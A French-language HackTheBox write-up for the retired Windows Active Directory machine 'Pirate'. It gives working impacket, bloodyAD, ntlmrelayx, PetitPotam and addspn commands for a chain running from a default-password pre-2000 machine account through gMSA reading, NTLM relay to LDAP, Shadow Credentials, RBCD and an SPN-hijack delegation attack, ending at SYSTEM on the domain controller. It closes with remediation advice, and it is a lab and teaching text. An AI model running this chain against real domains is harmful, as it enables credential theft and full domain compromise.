---
id: "HTB-2026-PIRATE"
title: "HTB Pirate : writeup Pre-2k vers Domain Admin (Difficile Windows)"
seoTitle: "HTB Pirate : writeup Pre-2k vers Domain Admin"
seoDescription: "Writeup HTB Pirate (pirate.htb), Windows AD difficile : compte machine pre-2000, gMSA, relais LDAP et RBCD, puis SPN/KCD détourné vers Domain Admin."
excerpt: "Writeup HTB Pirate (pirate.htb), Windows AD difficile : compte machine pre-2000, gMSA, relais LDAP et RBCD, puis SPN/KCD détourné vers Domain Admin."
date: "2026-12-08"
updated: "2026-12-08"
retired: "2026-09-05"
tags: ["WRITEUP", "HACKTHEBOX", "WINDOWS", "HARD", "ACTIVE-DIRECTORY", "GMSA", "RBCD", "KCD", "NTLM-RELAY", "SHADOW-CREDENTIALS"]
category: "WRITEUP"
platform: "HACKTHEBOX"
target_os: "WINDOWS"
difficulty: "HARD"
icon: "Terminal"
author: "0x7CC"
published: true
---

## Le chemin suivi

Pirate est une machine Windows AD difficile qui enchaîne cinq primitives distinctes de délégation et de relais. La chaîne des notes est : **un compte machine pre-Windows 2000 (`MS01$`) → lecture d'un mot de passe gMSA qu'il est autorisé à récupérer → pivot vers un sous-réseau interne → coercition de `WEB01` et relais vers LDAP pour des Shadow Credentials → RBCD/S4U pour dumper `WEB01` et récupérer `a.white` → `ForceChangePassword` vers `a.white_adm` → un détournement de SPN en délégation contrainte Kerberos qui forge un ticket accepté par le DC → SYSTEM sur le DC**. Chaque étape est un abus de Kerberos ou d'ACL ; rien ne repose sur un bug mémoire.

`pirate.htb` est le domaine, `DC01.pirate.htb` le DC, et `WEB01` (`192.168.100.2`) un hôte interne. `<LAB_IP>` est l'adresse par session ; mots de passe, hashes et flags sont masqués. L'horloge du DC avance d'environ 7 heures, donc `faketime` et un `krb5.conf` adapté sont mis en place d'abord.

## Reconnaissance et l'ouverture de relais

```bash
nmap -sCV -p- <LAB_IP> -oA nmap_full
```

L'hôte est un contrôleur de domaine (DNS, Kerberos, LDAP/S, SMB, WinRM). Valider les identifiants `pentest` fournis contre SMB et LDAP révèle le détail pivot : **la signature SMB est requise, mais la signature LDAP ne l'est pas**. Un LDAP non signé est une invitation permanente à un relais NTLM plus tard.

## Pourquoi un compte pre-Windows 2000 est un point d'entrée gratuit

Les comptes machine « compatibles pre-Windows 2000 » sont créés dans un état prévisible : les drapeaux User-Account-Control `WORKSTATION_TRUST_ACCOUNT | PASSWD_NOTREQD` (valeur `4128`), et — par convention de longue date — un mot de passe égal au `sAMAccountName` du compte sans le `$` final, en minuscules. Si ces comptes ne sont jamais joints/réinitialisés, ce mot de passe fonctionne encore.

On les interroge via LDAP :

```bash
# objets ordinateur avec userAccountControl=4128
```

Deux apparaissent : `MS01$` et `EXCH01$`. Demander un TGT pour `MS01$` avec le mot de passe de convention réussit :

```bash
impacket-getTGT 'pirate.htb/MS01$:<MS01_PASSWORD>' -dc-ip <LAB_IP>
```

## Du compte machine au gMSA

### Pourquoi `MS01$` peut lire un mot de passe de service

Les comptes de service gérés de groupe (gMSA) stockent leur mot de passe dans l'AD, lisible uniquement par les principaux listés dans `msDS-GroupMSAMembership`/`msDS-AllowedToRetrieveManagedPassword`. `MS01$` détient ce droit sur `gMSA_ADCS_prod$` : avec son TGT, on peut lire le blob de mot de passe géré du gMSA et en dériver son hash NT :

```bash
export KRB5CCNAME=MS01.ccache
bloodyAD -d pirate.htb --host DC01.pirate.htb -k get object "gMSA_ADCS_prod$" --attr msDS-ManagedPassword
```

Le hash du gMSA s'authentifie sur WinRM du DC (`Pwn3d!`) :

```bash
evil-winrm -i <LAB_IP> -u 'gMSA_ADCS_prod$' -H <GMSA_HASH>
```

## Pivot vers le sous-réseau interne

`ipconfig /all` montre que le DC est multi-homed avec une seconde carte sur `192.168.100.0/24`. On déploie un agent Ligolo-ng depuis la session WinRM, on le reconnecte à un proxy local, et on route le sous-réseau. Le scan trouve `WEB01` à `192.168.100.2` — surtout, avec la **signature SMB désactivée**, ce qui en fait une cible de relais/coercition.

## Coercer WEB01 et relayer pour des Shadow Credentials

### Pourquoi coercition + relais donne le contrôle

On détient un compte gMSA et WEB01 fait confiance au domaine ; comme LDAP sur le DC accepte les binds non signés, une authentification forcée de WEB01 peut être *relayée* vers le service LDAP du DC et servir à écrire les propres attributs de WEB01 — précisément `msDS-KeyCredentialLink` (Shadow Credentials), ce qui permet de s'authentifier en tant que `WEB01$` via un certificat.

On met en place `ntlmrelayx` contre LDAP (avec un listener inverse Ligolo pour renvoyer le SMB forcé vers l'attaquant, puisque 445/80 sont occupés sur le DC), puis on coerce le WebClient de WEB01 avec PetitPotam :

```bash
sudo impacket-ntlmrelayx -t ldap://<LAB_IP> --remove-mic --shadow-credentials --delegate-access -smb2support
python3 PetitPotam.py -u 'gMSA_ADCS_prod$' -p '' -d pirate.htb -hashes ':<GMSA_HASH>' "192.168.100.1@8080/test" 192.168.100.2
```

Le relais écrit des Shadow Credentials pour `WEB01$`.

## RBCD / S4U pour dumper WEB01

Avec la clé de Shadow Credential, on obtient un TGT `WEB01$` et on réalise S4U2Self + S4U2Proxy pour demander un ticket de service impersonant Administrator pour `cifs/WEB01` — puis on dumpe les secrets de WEB01 :

```bash
impacket-getST -spn 'cifs/WEB01.pirate.htb' -impersonate Administrator -dc-ip <LAB_IP> 'pirate.htb/<SHADOW_CRED>'
export KRB5CCNAME=Administrator@cifs_WEB01.pirate.htb@PIRATE.HTB.ccache
impacket-secretsdump -k -no-pass WEB01.pirate.htb -target-ip 192.168.100.2
```

Le dump révèle un `DefaultPassword` d'autologon en clair pour `a.white`.

## Ascension finale : KCD avec transition de protocole et détournement de SPN

En suivant BloodHound, `a.white` possède `ForceChangePassword` sur `a.white_adm` ; on le réinitialise, et on note que `a.white_adm` détient **WriteSPN** sur l'objet ordinateur du DC lui-même, `DC01$`.

### Pourquoi détourner un SPN forge un accès au DC

`a.white` est configuré pour la délégation contrainte Kerberos *avec transition de protocole* vers `HTTP/WEB01.pirate.htb`. La transition de protocole signifie qu'il peut demander un ticket de service pour *n'importe quel* utilisateur vers ce SPN. Si l'on déplace le SPN `HTTP/WEB01.pirate.htb` sur `DC01$` (via WriteSPN), le KDC croit désormais que ce service réside sur le DC. On demande alors un ticket pour Administrator vers lui, et on réécrit la classe de service en `cifs/DC01` avec `-altservice`. Comme le ticket résultant est chiffré avec la clé à long terme du DC, le DC l'accepte comme valide.

```bash
# retirer le SPN de WEB01$ et l'ajouter à DC01$ (WriteSPN)
python3 krbrelayx/addspn.py -u 'pirate.htb\a.white_adm' -p '<AWADM_PASSWORD>' -t 'DC01$' -s 'HTTP/WEB01.pirate.htb' <LAB_IP>
# forger le ticket de service en réécrivant vers cifs/DC01
impacket-getST -spn 'HTTP/WEB01.pirate.htb' -impersonate Administrator -dc-ip <LAB_IP> \
  'pirate.htb/a.white_adm:<AWADM_PASSWORD>' -altservice 'cifs/DC01.pirate.htb'
export KRB5CCNAME=Administrator@cifs_DC01.pirate.htb@PIRATE.HTB.ccache
```

Ce ticket accorde SYSTEM sur le DC, et le flag root :

```bash
impacket-psexec -k -no-pass DC01.pirate.htb
```

## Remédiation et vérifications

- Réinitialiser et provisionner correctement les comptes machine pre-Windows 2000 ; ne jamais laisser un compte dont le mot de passe égale son nom. Auditer les `userAccountControl` contenant `PASSWD_NOTREQD`.
- Exiger la signature LDAP et le channel binding sur les contrôleurs de domaine pour que les authentifications forcées ne puissent pas être relayées vers LDAP.
- Désactiver le service WebClient là où il est inutile et segmenter les sous-réseaux internes pour qu'une carte compromise du DC ne puisse pas atteindre et coercer `WEB01`.
- Restreindre qui peut récupérer les mots de passe gMSA, et éviter de stocker un `DefaultPassword` d'autologon dans le registre.
- Contrôler strictement `WriteSPN` sur les objets contrôleurs de domaine et revoir les configurations de délégation contrainte avec transition de protocole — ce sont de puissantes primitives d'impersonation.

## Références

- Notes de lab : `rstride/htb` `box/windows/hard/pirate/writeup.md`
- [0xdf — HTB: Pirate](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html) (date de retrait : 05 sep. 2026)
- [SpecterOps — Shadow Credentials (msDS-KeyCredentialLink)](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab)
